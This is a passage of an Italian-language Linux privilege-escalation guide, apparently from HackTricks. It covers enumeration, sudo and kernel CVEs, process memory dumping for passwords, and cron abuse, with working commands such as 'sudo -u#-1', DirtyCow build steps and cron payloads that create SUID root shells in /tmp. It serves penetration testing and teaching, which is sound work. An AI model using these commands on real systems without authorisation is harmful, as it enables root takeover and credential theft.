# <span class="translation-source-anchor" id="linux-privilege-escalation"></span>Escalation dei privilegi in Linux

{{#include ../../../banners/hacktricks-training.md}}

Per un quadro più ampio e per i flussi di lavoro storici di enumerazione, consulta le risorse g0tmi1k, Payatu, SANS, LPE Workshop, Linux-Privilege-Escalation e linux-private-i elencate nei riferimenti.<sup>[[5]](#references)[[6]](#references)[[7]](#references)[[10]](#references)[[11]](#references)[[13]](#references)</sup>

## <span class="translation-source-anchor" id="system-information"></span>Informazioni di sistema

### <span class="translation-source-anchor" id="os-info"></span>Informazioni sul sistema operativo

Iniziamo a raccogliere informazioni sul sistema operativo in esecuzione

```bash
(cat /proc/version || uname -a ) 2>/dev/null
lsb_release -a 2>/dev/null # old, not by default on many systems
cat /etc/os-release 2>/dev/null # universal on modern systems
```

### Percorso

Se **hai i permessi di scrittura su una cartella qualsiasi all'interno della variabile `PATH`** , potresti riuscire a dirottare alcune librerie o binari:

```bash
echo $PATH
```

### <span class="translation-source-anchor" id="env-info"></span>Informazioni sull'ambiente

Ci sono informazioni interessanti, password o chiavi API nelle variabili d'ambiente?

```bash
(env || set) 2>/dev/null
```

### <span class="translation-source-anchor" id="kernel-exploits"></span>Exploit del kernel

Controlla la versione del kernel e verifica se esistono exploit utilizzabili per ottenere un'escalation dei privilegi

La [sezione Kernel/LPE/CVE](../../main-system-information/kernel-lpe-cves/README.md) raccoglie casi di escalation locale e rimanda agli approfondimenti sul kernel Linux nella sezione Binary Exploitation. Prima di testare un caso di studio, verifica la build e la configurazione interessate.

```bash
cat /proc/version
uname -a
searchsploit "Linux Kernel"
```

Puoi trovare un buon elenco di kernel vulnerabili e alcuni exploit **già compilati** qui: [https://github.com/lucyoa/kernel-exploits](https://github.com/lucyoa/kernel-exploits) e [exploit di exploitdb](https://gitlab.com/exploit-database/exploitdb-bin-sploits).<sup>[[12]](#references)</sup>\
Altri siti in cui trovare alcuni **exploit già compilati**: [https://github.com/bwbwbwbw/linux-exploit-binaries](https://github.com/bwbwbwbw/linux-exploit-binaries), [https://github.com/Kabot/Unix-Privilege-Escalation-Exploits-Pack](https://github.com/Kabot/Unix-Privilege-Escalation-Exploits-Pack)

Per estrarre da quel sito tutte le versioni vulnerabili del kernel, puoi eseguire:

```bash
curl https://raw.githubusercontent.com/lucyoa/kernel-exploits/master/README.md 2>/dev/null | grep "Kernels: " | cut -d ":" -f 2 | cut -d "<" -f 1 | tr -d "," | tr ' ' '\n' | grep -v "^\d\.\d$" | sort -u -r | tr '\n' ' '
```

Strumenti utili per cercare exploit del kernel:

[linux-exploit-suggester.sh](https://github.com/mzet-/linux-exploit-suggester)\
[linux-exploit-suggester2.pl](https://github.com/jondonas/linux-exploit-suggester-2)\
[linuxprivchecker.py](http://www.securitysift.com/download/linuxprivchecker.py) (da eseguire SULLA vittima; verifica gli exploit solo per il kernel 2.x)

Cerca sempre **la versione del kernel su Google**: magari è menzionata in qualche exploit e così potrai verificare che l'exploit sia valido.

Ulteriori tecniche di exploitation del kernel:

{{#ref}}
../../../binary-exploitation/linux-kernel-exploitation/adreno-a7xx-sds-rb-priv-bypass-gpu-smmu-kernel-rw.md
{{#endref}}
{{#ref}}
../../../binary-exploitation/linux-kernel-exploitation/arm64-static-linear-map-kaslr-bypass.md
{{#endref}}

### CVE-2016-5195 (DirtyCow)

Escalation dei privilegi in Linux - Linux Kernel <= 3.19.0-73.8

```bash
# make dirtycow stable
echo 0 > /proc/sys/vm/dirty_writeback_centisecs
g++ -Wall -pedantic -O2 -std=c++11 -pthread -o dcow 40847.cpp -lutil
https://github.com/dirtycow/dirtycow.github.io/wiki/PoCs
https://github.com/evait-security/ClickNRoot/blob/master/1/exploit.c
```

### <span class="translation-source-anchor" id="sudo-version"></span>Versione di Sudo

In base alle versioni vulnerabili di sudo che compaiono in:

```bash
searchsploit sudo
```

Puoi verificare se la versione di sudo è vulnerabile usando questo grep.

```bash
sudo -V | grep "Sudo ver" | grep "1\.[01234567]\.[0-9]\+\|1\.8\.1[0-9]\*\|1\.8\.2[01234567]"
```

### Sudo < 1.9.17p1

Le versioni upstream di sudo dalla **1.9.14 alla 1.9.17** consentono agli utenti locali senza privilegi di ottenere i privilegi di root tramite l'opzione `--chroot`, quando sudo carica `/etc/nsswitch.conf` da una directory controllata dall'utente; upstream ha corretto il problema nella versione **1.9.17p1**. Controlla tutti i binari sudo eseguibili con setuid di root nei percorsi pertinenti, poiché `sudo -V` riporta solo il binario selezionato da `PATH`. I pacchetti delle distribuzioni possono applicare la correzione retroattivamente senza modificare la stringa della versione upstream, quindi verifica anche lo stato del pacchetto del fornitore. Consulta l'[avviso del manutentore di sudo](https://www.openwall.com/lists/oss-security/2025/06/30/3).<sup>[[28]](#references)[[29]](#references)</sup>

Ecco una [PoC](https://github.com/pr0v3rbs/CVE-2025-32463_chwoot) per sfruttare questa [vulnerabilità](https://nvd.nist.gov/vuln/detail/CVE-2025-32463). Prima di eseguire l'exploit, assicurati che la tua versione di `sudo` sia vulnerabile e supporti la funzionalità `chroot`.  

Per ulteriori informazioni, consulta l'[avviso originale sulla vulnerabilità](https://www.stratascale.com/resource/cve-2025-32463-sudo-chroot-elevation-of-privilege/).<sup>[[28]](#references)</sup>

### <span class="translation-source-anchor" id="sudo-host-based-rules-bypass-cve-2025-32462"></span>Elusione delle regole sudo basate sull'host (CVE-2025-32462)

Le versioni upstream di sudo dalla **1.8.8 alla 1.9.17** possono valutare le regole sudoers basate sull'host usando il **nome host fornito dall'utente** da `sudo -h <host>` invece del **nome host effettivo**; upstream ha corretto il problema nella versione **1.9.17p1**. L'utente deve comunque disporre di una voce sudoers corrispondente sull'host selezionato. Esamina anche le correzioni retroattive dei fornitori e i binari sudo alternativi, oltre ai criteri locali. Consulta l'[avviso del manutentore di sudo](https://www.openwall.com/lists/oss-security/2025/06/30/2).<sup>[[29]](#references)</sup>

Requirements:
- Versione di sudo vulnerabile
- Regole sudoers specifiche per host (l'host non è né il nome host corrente né `ALL`)

Esempio di pattern sudoers:

```
Host_Alias     SERVERS = devbox, prodbox
Host_Alias     PROD    = prodbox
alice          SERVERS, !PROD = NOPASSWD:ALL
```

Sfrutta la vulnerabilità falsificando l'host consentito:

```bash
sudo -h devbox id
sudo -h devbox -i
```

Se la risoluzione del nome selezionato resta bloccata, verifica come viene risolto quel nome sull'host. La semplice presenza di un nome in un log o in un file di configurazione non significa che sia risolvibile; inoltre, di norma, per modificare `/etc/hosts` sono necessari privilegi di scrittura.

#### sudo < v1.8.28

Questo [bypass upstream dell'UID Runas](https://ubuntu.com/security/CVE-2019-14287) richiede una regola sudo effettiva che consenta di eseguire un comando come `ALL` gli utenti, escludendo root, ad esempio `(ALL, !root) /bin/bash`. Il chiamante deve inoltre essere autorizzato a usare tale regola, compresi eventuali requisiti di autenticazione. Controlla l'avviso relativo al pacchetto installato: i fornitori hanno applicato la correzione retroattivamente in versioni il cui numero upstream visualizzato è ancora inferiore a 1.8.28. Una regola `!root` o una versione obsoleta, da sole, non confermano l'esposizione. Non testare un comando privilegiato durante l'enumerazione passiva.

```
sudo -u#-1 /bin/bash
```

### <span class="translation-source-anchor" id="dmesg-signature-verification-failed"></span>La verifica della firma di dmesg non è riuscita

Consulta **la macchina smasher2 di HTB** per un **esempio** di come si potrebbe sfruttare questa vulnerabilità

```bash
dmesg 2>/dev/null | grep "signature"
```

### <span class="translation-source-anchor" id="more-system-enumeration"></span>Ulteriore enumerazione del sistema

```bash
date 2>/dev/null #Date
(df -h || lsblk) #System stats
lscpu #CPU info
lpstat -a 2>/dev/null #Printers info
```

## <span class="translation-source-anchor" id="enumerate-possible-defenses"></span>Individua le possibili difese

### AppArmor

```bash
if [ `which aa-status 2>/dev/null` ]; then
    aa-status
  elif [ `which apparmor_status 2>/dev/null` ]; then
    apparmor_status
  elif [ `ls -d /etc/apparmor* 2>/dev/null` ]; then
    ls -d /etc/apparmor*
  else
    echo "Not found AppArmor"
fi
```

### Grsecurity

```bash
((uname -r | grep "\-grsec" >/dev/null 2>&1 || grep "grsecurity" /etc/sysctl.conf >/dev/null 2>&1) && echo "Yes" || echo "Not found grsecurity")
```

### PaX

```bash
(which paxctl-ng paxctl >/dev/null 2>&1 && echo "Yes" || echo "Not found PaX")
```

### Execshield

```bash
(grep "exec-shield" /etc/sysctl.conf || echo "Not found Execshield")
```

### SELinux

```bash
 (sestatus 2>/dev/null || echo "Not found sestatus")
```

### ASLR

```bash
cat /proc/sys/kernel/randomize_va_space 2>/dev/null
#If 0, not enabled
```

## <span class="translation-source-anchor" id="container-breakout"></span>Evasione dal container

Se ti trovi all'interno di un container, inizia dalla seguente sezione sulla sicurezza dei container, quindi passa alle pagine dedicate agli abusi specifici del runtime:


{{#ref}}
../../containers-namespaces/container-security/
{{#endref}}

## <span class="translation-source-anchor" id="drives"></span>Unità

Controlla **cosa è montato e smontato**, dove e perché. Se qualcosa è smontato, potresti provare a montarlo e verificare la presenza di informazioni private

```bash
ls /dev 2>/dev/null | grep -i "sd"
cat /etc/fstab 2>/dev/null | grep -v "^#" | grep -Pv "\W*\#" 2>/dev/null
#Check if credentials in fstab
grep -E "(user|username|login|pass|password|pw|credentials)[=:]" /etc/fstab /etc/mtab 2>/dev/null
```

## <span class="translation-source-anchor" id="useful-software"></span>Software utile

Individua i binari utili

```bash
which nmap aws nc ncat netcat nc.traditional wget curl ping gcc g++ make gdb base64 socat python python2 python3 python2.7 python2.6 python3.6 python3.7 perl php ruby xterm doas sudo fetch docker lxc ctr runc rkt kubectl 2>/dev/null
```

Inoltre, controlla se **è installato un compilatore**. Può essere utile se devi usare un exploit del kernel, poiché è consigliabile compilarlo sulla macchina in cui intendi usarlo (o su una macchina simile)

```bash
(dpkg --list 2>/dev/null | grep "compiler" | grep -v "decompiler\|lib" 2>/dev/null || yum list installed 'gcc*' 2>/dev/null | grep gcc 2>/dev/null; which gcc g++ 2>/dev/null || locate -r "/gcc[0-9\.-]\+$" 2>/dev/null | grep -v "/doc/")
```

### <span class="translation-source-anchor" id="vulnerable-software-installed"></span>Software vulnerabile installato

Controlla la **versione dei pacchetti e dei servizi installati**. Potrebbe esserci una vecchia versione di Nagios, ad esempio, sfruttabile per ottenere privilegi elevati…\
È consigliabile controllare manualmente la versione dei software installati più sospetti.

```bash
dpkg -l #Debian
rpm -qa #Centos
```

Se hai accesso SSH alla macchina, puoi anche usare **OpenVAS** per verificare la presenza di software obsoleto e vulnerabile installato al suo interno.

> [!NOTE] > _Nota che questi comandi mostrano molte informazioni, per lo più inutili. È quindi consigliabile usare applicazioni come OpenVAS o simili, che verificano se le versioni dei software installati sono vulnerabili a exploit noti_

## <span class="translation-source-anchor" id="processes"></span>Processi

Esamina **quali processi** sono in esecuzione e verifica se qualcuno dispone di **privilegi superiori a quelli necessari** (ad esempio, Tomcat eseguito da root).

```bash
ps aux
ps -ef
top -n 1
```

Controlla sempre se sono in esecuzione [**debugger di Electron/CEF/Chromium** : potresti sfruttarli per ottenere privilegi elevati](../../software-information/electron-cef-chromium-debugger-abuse.md). **Linpeas** li rileva cercando il parametro `--inspect` nella riga di comando del processo.\
Controlla anche **i tuoi privilegi sui binari dei processi**: potresti riuscire a sovrascriverne qualcuno.

### <span class="translation-source-anchor" id="cross-user-parent-child-chains"></span>Catene padre-figlio tra utenti diversi

Un processo figlio eseguito con un **utente diverso** da quello del padre non è automaticamente dannoso, ma è un utile **segnale per il triage**. Alcune transizioni sono previste (`root` che avvia un utente di servizio, gestori di accesso che creano processi di sessione), ma catene insolite possono rivelare wrapper, strumenti di debug, persistenza o confini di fiducia deboli a runtime.

Controllo rapido:

```bash
ps -eo pid,ppid,user,comm,args --sort=ppid
pstree -alp
```

Se trovi una catena inattesa, esamina la riga di comando del processo padre e tutti i file che ne influenzano il comportamento (`config`, `EnvironmentFile`, script di supporto, directory di lavoro, argomenti scrivibili). In diversi casi reali di escalation dei privilegi, il processo figlio non era scrivibile, ma lo erano la **configurazione controllata dal processo padre** o la catena di script di supporto.

### <span class="translation-source-anchor" id="deleted-executables-and-deleted-open-files"></span>Eseguibili eliminati e file aperti eliminati

Gli artefatti di runtime sono spesso ancora accessibili **dopo l'eliminazione**. Questo è utile sia per l'escalation dei privilegi sia per recuperare prove da un processo che ha già aperto file sensibili.

Controlla la presenza di eseguibili eliminati:

```bash
pid=<PID>
ls -l /proc/$pid/exe
readlink /proc/$pid/exe
tr '\0' ' ' </proc/$pid/cmdline; echo
```

Se `/proc/<PID>/exe` punta a `(deleted)`, il processo sta ancora eseguendo dalla memoria la vecchia immagine binaria. È un forte segnale da approfondire perché:

- l'eseguibile rimosso potrebbe contenere stringhe interessanti o credenziali
- il processo in esecuzione potrebbe ancora esporre descrittori di file utili
- un binario privilegiato eliminato può indicare manomissioni recenti o un tentativo di ripulire le tracce

Raccogli i file aperti ma eliminati a livello globale:

```bash
lsof +L1
```

Se trovi un descrittore interessante, recuperalo direttamente:

```bash
ls -l /proc/<PID>/fd
cat /proc/<PID>/fd/<FD>
```

Questo è particolarmente utile quando un processo ha ancora aperto un segreto, uno script, un'esportazione di database o un file flag eliminati.

### <span class="translation-source-anchor" id="process-monitoring"></span>Monitoraggio dei processi

Puoi usare strumenti come [**pspy**](https://github.com/DominicBreuker/pspy) per monitorare i processi. Può essere molto utile per identificare processi vulnerabili eseguiti frequentemente o all'avverarsi di una serie di condizioni.

#### <span class="translation-source-anchor" id="linux-procmon-under-sudo"></span>ProcMon di Linux con sudo

[ProcMon per Linux](https://github.com/microsoft/ProcMon-for-Linux) può tracciare processi e chiamate di sistema selezionati e salvare una traccia SQLite. Se `sudo -l` consente di eseguire senza restrizioni il comando `procmon` con privilegi di root, valuta se potrebbe osservare l'input o l'output del processo di un altro utente. L'autorizzazione è soltanto un elemento da approfondire: contano il supporto al tracciamento, le policy effettive e l'attività di un processo adatto. I file di traccia possono contenere segreti; esamina quindi con attenzione le esportazioni autorizzate ed evita di raccogliere dati di processi non pertinenti.

### <span class="translation-source-anchor" id="process-memory"></span>Memoria dei processi

Alcuni servizi di un server salvano **le credenziali in chiaro nella memoria**.\
Normalmente servono **privilegi di root** per leggere la memoria dei processi appartenenti ad altri utenti; perciò questa operazione è in genere più utile se si è già root e si vogliono individuare altre credenziali.\
Tuttavia, ricorda che **come utente normale puoi leggere la memoria dei processi di cui sei proprietario**.

> [!WARNING]
> Nota che oggi la maggior parte delle macchine **non consente ptrace per impostazione predefinita** , il che significa che non puoi eseguire il dump di altri processi appartenenti al tuo utente non privilegiato.
>
> Il file _**/proc/sys/kernel/yama/ptrace_scope**_ controlla l'accessibilità di ptrace:
>
> - **kernel.yama.ptrace_scope = 0**: è possibile eseguire il debug di tutti i processi, purché abbiano lo stesso UID. Questo è il modo classico in cui funzionava ptrace.
> - **kernel.yama.ptrace_scope = 1**: è possibile eseguire il debug solo di un processo figlio.
> - **kernel.yama.ptrace_scope = 2**: solo un amministratore può usare ptrace, poiché è richiesta la capability CAP_SYS_PTRACE.
> - **kernel.yama.ptrace_scope = 3**: nessun processo può essere tracciato con ptrace. Una volta impostato questo valore, è necessario riavviare il sistema per poter usare nuovamente ptrace.

Un processo con lo stesso UID che sblocca brevemente un archivio di password può costituire un confine di sicurezza separato per le credenziali. Se il tracciamento è consentito, un processo attivo e scaricabile può esporre la password dell'archivio tramite le chiamate di sistema di input o la memoria, anche se il file dell'archivio cifrato rimane protetto. `ptrace_scope=0` è solo uno dei prerequisiti: devono essere compatibili anche le credenziali, il processo di destinazione deve essere scaricabile e occorre considerare gli altri moduli di sicurezza di Linux e la durata del processo. Per stabilire se una voce dell'archivio può essere riutilizzata per accedere a Unix come root, è necessario un controllo separato. L'enumerazione di routine dovrebbe segnalare la policy e i percorsi dei processi o degli archivi candidati, senza acquisire input né stampare segreti. Consulta la [documentazione di Yama del kernel](https://cdn.kernel.org/doc/html/latest/admin-guide/LSM/Yama.html) e i [controlli di accesso di ptrace](https://man7.org/linux/man-pages/man2/ptrace.2.html).

#### GDB

Se hai accesso alla memoria di un servizio FTP, per esempio, puoi ottenere l'heap e cercarvi le credenziali.

```bash
gdb -p <FTP_PROCESS_PID>
(gdb) info proc mappings
(gdb) q
(gdb) dump memory /tmp/mem_ftp <START_HEAD> <END_HEAD>
(gdb) q
strings /tmp/mem_ftp #User and password
```

#### <span class="translation-source-anchor" id="gdb-script"></span>Script GDB

```bash:dump-memory.sh
#!/bin/bash
#./dump-memory.sh <PID>
grep rw-p /proc/$1/maps \
    | sed -n 's/^\([0-9a-f]*\)-\([0-9a-f]*\) .*$/\1 \2/p' \
    | while read start stop; do \
    gdb --batch --pid $1 -ex \
    "dump memory $1-$start-$stop.dump 0x$start 0x$stop"; \
done
```

#### <span class="translation-source-anchor" id="procpidmaps--procpidmem"></span>/proc/$pid/maps e /proc/$pid/mem

Per un determinato ID di processo, **maps mostra come è mappata la memoria nello spazio di indirizzamento virtuale del processo** ; mostra anche le **autorizzazioni di ciascuna regione mappata**. Il file pseudo **mem** **espone la memoria stessa dei processi**. Dal file **maps** sappiamo quali **regioni di memoria sono leggibili** e quali sono i loro offset. Usiamo queste informazioni per **posizionarci nel file mem ed eseguire il dump di tutte le regioni leggibili** in un file.

```bash
procdump()
(
    cat /proc/$1/maps | grep -Fv ".so" | grep " 0 " | awk '{print $1}' | ( IFS="-"
    while read a b; do
        dd if=/proc/$1/mem bs=$( getconf PAGESIZE ) iflag=skip_bytes,count_bytes \
           skip=$(( 0x$a )) count=$(( 0x$b - 0x$a )) of="$1_mem_$a.bin"
    done )
    cat $1*.bin > $1.dump
    rm $1*.bin
)
```

#### /dev/mem

`/dev/mem` fornisce accesso alla memoria **fisica** del sistema, non a quella virtuale. È possibile accedere allo spazio degli indirizzi virtuali del kernel tramite /dev/kmem.\
In genere, `/dev/mem` è leggibile solo da **root** e dal gruppo **kmem** .

```
strings /dev/mem -n10 | grep -i PASS
```

### <span class="translation-source-anchor" id="procdump-for-linux"></span>ProcDump per Linux

ProcDump è una reinterpretazione per Linux del classico strumento ProcDump della suite Sysinternals per Windows. Scaricalo da [https://github.com/Sysinternals/ProcDump-for-Linux](https://github.com/Sysinternals/ProcDump-for-Linux)

```
procdump -p 1714

ProcDump v1.2 - Sysinternals process dump utility
Copyright (C) 2020 Microsoft Corporation. All rights reserved. Licensed under the MIT license.
Mark Russinovich, Mario Hewardt, John Salem, Javid Habibi
Monitors a process and writes a dump file when the process meets the
specified criteria.

Process:		sleep (1714)
CPU Threshold:		n/a
Commit Threshold:	n/a
Thread Threshold:		n/a
File descriptor Threshold:		n/a
Signal:		n/a
Polling interval (ms):	1000
Threshold (s):	10
Number of Dumps:	1
Output directory for core dumps:	.

Press Ctrl-C to end monitoring without terminating the process.

[20:20:58 - WARN]: Procdump not running with elevated credentials. If your uid does not match the uid of the target process procdump will not be able to capture memory dumps
[20:20:58 - INFO]: Timed:
[20:21:00 - INFO]: Core dump 0 generated: ./sleep_time_2021-11-03_20:20:58.1714
```

### <span class="translation-source-anchor" id="tools"></span>Strumenti

Per eseguire il dump della memoria di un processo, puoi usare:

- [**https://github.com/Sysinternals/ProcDump-for-Linux**](https://github.com/Sysinternals/ProcDump-for-Linux)
- [**https://github.com/hajzer/bash-memory-dump**](https://github.com/hajzer/bash-memory-dump) (root) - \_Puoi rimuovere manualmente i requisiti di root ed eseguire il dump di un processo di tua proprietà
- Script A.5 da [**https://www.delaat.net/rp/2016-2017/p97/report.pdf**](https://www.delaat.net/rp/2016-2017/p97/report.pdf) (è necessario root)

### <span class="translation-source-anchor" id="credentials-from-process-memory"></span>Credenziali dalla memoria dei processi

#### <span class="translation-source-anchor" id="manual-example"></span>Esempio manuale

Se trovi il processo dell'autenticatore in esecuzione:

```bash
ps -ef | grep "authenticator"
root      2027  2025  0 11:46 ?        00:00:00 authenticator
```

Puoi eseguire il dump del processo (consulta le sezioni precedenti per scoprire i diversi modi di eseguire il dump della memoria di un processo) e cercare le credenziali al suo interno:

```bash
./dump-memory.sh 2027
strings *.dump | grep -i password
```

#### mimipenguin

Lo strumento [**https://github.com/huntergregal/mimipenguin**](https://github.com/huntergregal/mimipenguin) **ruba le credenziali in testo chiaro dalla memoria** e da alcuni **file noti**. Per funzionare correttamente richiede i privilegi di root.

| Funzionalità                                           | Nome del processo         |
| ------------------------------------------------- | -------------------- |
| Password GDM (desktop Kali, desktop Debian)       | gdm-password         |
| Gnome Keyring (desktop Ubuntu, desktop ArchLinux) | gnome-keyring-daemon |
| LightDM (desktop Ubuntu)                          | lightdm              |
| VSFTPd (connessioni FTP attive)                   | vsftpd               |
| Apache2 (sessioni HTTP Basic Auth attive)         | apache2              |
| OpenSSH (sessioni SSH attive - uso di sudo)        | sshd:                |

#### <span class="translation-source-anchor" id="search-regexestruffleproc"></span>Espressioni regolari di ricerca/[truffleproc](https://github.com/controlplaneio/truffleproc)

```bash
# un truffleproc.sh against your current Bash shell (e.g. $$)
./truffleproc.sh $$
# coredumping pid 6174
Reading symbols from od...
Reading symbols from /usr/lib/systemd/systemd...
Reading symbols from /lib/systemd/libsystemd-shared-247.so...
Reading symbols from /lib/x86_64-linux-gnu/librt.so.1...
[...]
# extracting strings to /tmp/tmp.o6HV0Pl3fe
# finding secrets
# results in /tmp/tmp.o6HV0Pl3fe/results.txt
```

## <span class="translation-source-anchor" id="scheduledcron-jobs"></span>Attività pianificate/Cron

### <span class="translation-source-anchor" id="crontab-ui-alseambusher-running-as-root--web-based-scheduler-privesc"></span>Interfaccia utente di Crontab (alseambusher) in esecuzione come root – escalation dei privilegi tramite scheduler web

Se un pannello web «Crontab UI» (alseambusher/crontab-ui) è in esecuzione come root ed è associato solo all'interfaccia di loopback, puoi comunque raggiungerlo tramite inoltro locale delle porte SSH e creare un'attività con privilegi elevati per ottenere un'escalation.<sup>[[1]](#references)[[4]](#references)</sup>

Procedura tipica
- Individua la porta accessibile solo tramite loopback (ad es. 127.0.0.1:8000) e il realm Basic Auth con `ss -ntlp` / `curl -v localhost:8000`
- Trova le credenziali negli artefatti operativi:
  - Backup/script con `zip -P <password>`
  - unità systemd che espone `Environment="BASIC_AUTH_USER=..."`, `Environment="BASIC_AUTH_PWD=..."`
- Crea il tunnel e accedi:
```bash
ssh -L 9001:localhost:8000 user@target
# browse http://localhost:9001 and authenticate
```
- Crea un'attività con privilegi elevati ed eseguila subito (crea una shell SUID):
```bash
# Name: escalate
# Command:
cp /bin/bash /tmp/rootshell && chmod 6777 /tmp/rootshell
```
- Usala:
```bash
/tmp/rootshell -p   # root shell
```

Rafforzamento della sicurezza
- Non eseguire Crontab UI come root; limita l'accesso con un utente dedicato e autorizzazioni minime
- Associa il servizio a localhost e limita ulteriormente l'accesso tramite firewall/VPN; non riutilizzare le password
- Evita di incorporare segreti nei file di unità; usa archivi di segreti o un EnvironmentFile accessibile solo a root
- Abilita l'audit e la registrazione per le esecuzioni di attività su richiesta

Controlla se qualche attività pianificata è vulnerabile. Forse puoi sfruttare uno script eseguito da root (vulnerabilità con caratteri jolly? Puoi modificare file usati da root? Usare collegamenti simbolici? Creare file specifici nella directory usata da root?).

```bash
crontab -l
ls -al /etc/cron* /etc/at*
cat /etc/cron* /etc/at* /etc/anacrontab /var/spool/cron/crontabs/root 2>/dev/null | grep -v "^#"
```

Se viene usato `run-parts`, controlla quali nomi verranno effettivamente eseguiti:

```bash
run-parts --test /etc/cron.hourly
run-parts --test /etc/cron.daily
```

In questo modo eviti i falsi positivi. Una directory periodica scrivibile è utile solo se il nome del file del tuo payload rispetta le regole locali di `run-parts`.

### <span class="translation-source-anchor" id="cron-path"></span>Percorso di Cron

Ad esempio, all'interno di _/etc/crontab_ puoi trovare il PATH: _PATH=**/home/user**:/usr/local/sbin:/usr/local/bin:/sbin:/bin:/usr/sbin:/usr/bin_

(_Nota che l'utente "user" ha i permessi di scrittura su /home/user_)

Se in questo crontab l'utente root prova a eseguire un comando o uno script senza impostare il percorso. Ad esempio: _\* \* \* \* root overwrite.sh_\
Allora puoi ottenere una shell root usando:

```bash
echo 'cp /bin/bash /tmp/bash; chmod +s /tmp/bash' > /home/user/overwrite.sh
#Wait cron job to be executed
/tmp/bash -p #The effective uid and gid to be set to the real uid and gid
```

### <span class="translation-source-anchor" id="cron-using-a-script-with-a-wildcard-wildcard-injection"></span>Cron che usa uno script con un carattere jolly (iniezione tramite caratteri jolly)

Se uno script eseguito da root contiene un «\*» all’interno di un comando, puoi sfruttarlo per provocare situazioni impreviste (come un’escalation dei privilegi). Esempio:

```bash
rsync -a *.sh rsync://host.back/src/rbd #You can create a file called "-e sh myscript.sh" so the script will execute our script
```

**Se il carattere jolly è preceduto da un percorso come** _**/some/path/\***_ **, non è vulnerabile (nemmeno** _./\*_ **lo è).**

Consulta la pagina seguente per altri trucchi di sfruttamento dei caratteri jolly:


{{#ref}}
../../interesting-files-permissions/wildcards-spare-tricks.md
{{#endref}}


### <span class="translation-source-anchor" id="bash-arithmetic-expansion-injection-in-cron-log-parsers"></span>Iniezione nell'espansione aritmetica di Bash nei parser dei log di cron

L'aritmetica di Bash può interpretare testo non attendibile come un'espressione. Nei contesti di Bash interessati, un indice di array all'interno di quell'espressione può valutare una sostituzione di comando. Se un parser/cron con privilegi inserisce testo di log controllato da un utente malintenzionato in un confronto aritmetico di questo tipo, la sostituzione può essere eseguita con l'identità del parser.<sup>[[22]](#references)</sup> Ciò dipende dall'espressione Bash esatta e dalla versione; una stringa semplice `$(...)0` in una variabile espansa non costituisce, da sola, una dimostrazione affidabile di una nuova valutazione.

L'input può provenire anche dai metadati di un file o da un altro campo letto da una posizione scrivibile dall'utente. Ad esempio, uno script di pulizia con privilegi che legge il tag `Producer` di un'immagine e lo confronta con `[[ "$producer" -eq "expected" ]]` esegue un confronto aritmetico, anche se la variabile è tra virgolette. Traccia l'identità con cui viene eseguita l'attività pianificata, i file che possono fornire il tag, le eventuali trasformazioni applicate prima del confronto e il comportamento esatto di Bash. Per le etichette testuali, usa un confronto tra stringhe; per i numeri, convalida l'input come cifre decimali prima di eseguire operazioni aritmetiche. Consulta le [regole aritmetiche di Bash](https://www.gnu.org/software/bash/manual/html_node/Shell-Arithmetic.html).

- Schema tipicamente vulnerabile:
  ```bash
  #!/bin/bash
  # Example: parse a log and "sum" a count field coming from the log
  while IFS=',' read -r ts user count rest; do
      # count is untrusted if the log is attacker-controlled
      (( total += count ))     # or: let "n=$count"
  done < /var/www/app/log/application.log
  ```

- Verifica sicura del comportamento in locale per il meccanismo dell'indice di array (senza processi con privilegi né modifiche ai file):
  ```bash
  code='x[$(printf marker >&2)]'
  [[ 200 -eq "$code" ]]
  # Bash may print "marker" while evaluating the arithmetic operand.
  ```

Traccia lo script pianificato effettivo e il percorso letterale del file che apre. Anche quando il file di log non è scrivibile, un utente che può scrivere ed attraversare la directory padre, se priva dello sticky bit, potrebbe sostituirne la voce; `namei -l` aiuta a distinguere questi permessi. Un percorso di log diverso e scrivibile, uno scheduler non leggibile o un parser che non valuta mai quel campo come aritmetica Bash non dimostrano che questa via sia praticabile.

### <span class="translation-source-anchor" id="cron-script-overwriting-and-symlink"></span>Sovrascrittura di script cron e collegamenti simbolici

Se **puoi modificare uno script cron** eseguito da root, puoi ottenere una shell molto facilmente:

```bash
echo 'cp /bin/bash /tmp/bash; chmod +s /tmp/bash' > </PATH/CRON/SCRIPT>
#Wait until it is executed
/tmp/bash -p
```

Se lo script eseguito da root usa una **directory a cui hai accesso completo**, potrebbe essere utile eliminare quella cartella e **creare un collegamento simbolico a un'altra cartella** che contiene uno script controllato da te

```bash
ln -d -s </PATH/TO/POINT> </PATH/CREATE/FOLDER>
```

### <span class="translation-source-anchor" id="symlink-validation-and-safer-file-handling"></span>Convalida dei collegamenti simbolici e gestione più sicura dei file

Quando esamini script/binari con privilegi elevati che leggono o scrivono file tramite percorso, verifica come gestiscono i collegamenti:

- `stat()` segue un collegamento simbolico e restituisce i metadati della destinazione.
- `lstat()` restituisce i metadati del collegamento stesso.
- `readlink -f` e `namei -l` aiutano a risolvere la destinazione finale e mostrano i permessi di ogni componente del percorso.

```bash
readlink -f /path/to/link
namei -l /path/to/link
```

Per chi si occupa di difesa o sviluppo, alcune pratiche più sicure contro gli attacchi tramite collegamenti simbolici includono:

- `O_EXCL` con `O_CREAT`: fallisce se il percorso esiste già (impedisce l'uso di collegamenti/file creati in precedenza dall'attaccante).
- `openat()`: opera in relazione a un descrittore di file di una directory attendibile.
- `mkstemp()`: crea file temporanei in modo atomico con permessi sicuri.

### <span class="translation-source-anchor" id="custom-signed-cron-binaries-with-writable-payloads"></span>Binari cron con firma personalizzata e payload scrivibili
Un utente normale che può scrivere nel binario esatto eseguito da un cron job di root potrebbe oltrepassare un confine di privilegi, ma un controllo della firma personalizzato può rifiutare una sostituzione non firmata. Nel caso documentato, il file ELF di proprietà di root aveva i permessi `0760`, che consentivano a un membro del suo gruppo di modificarlo e al proprietario root di eseguirlo. Una traccia visibile del processo mostrava `objcopy` estrarre `.text_sig` prima che il job eseguisse il binario; lo script completo di verifica non era leggibile.<sup>[[2]](#references)</sup>

La sostituzione riuscita era stata firmata con materiale di firma privato trapelato, usando un firmatario ELF. La relativa [documentazione del formato](https://github.com/NUAA-WatchDog/linux-elf-binary-signer) descrive una sezione di firma derivata da `.text` dell'eseguibile. Non è dimostrato che aggiungere semplicemente un certificato o una stringa corrispondente a `.text_sig` sia sufficiente a soddisfare il verificatore non visibile. Prima di concludere che un binario firmato e scrivibile sia sfruttabile, verifica il percorso effettivamente pianificato, l'accesso effettivo in scrittura, l'esecuzione come root e i criteri del verificatore. Una sezione `.text_sig`, da sola, è soltanto un indizio da approfondire.

### <span class="translation-source-anchor" id="frequent-cron-jobs"></span>Job cron frequenti

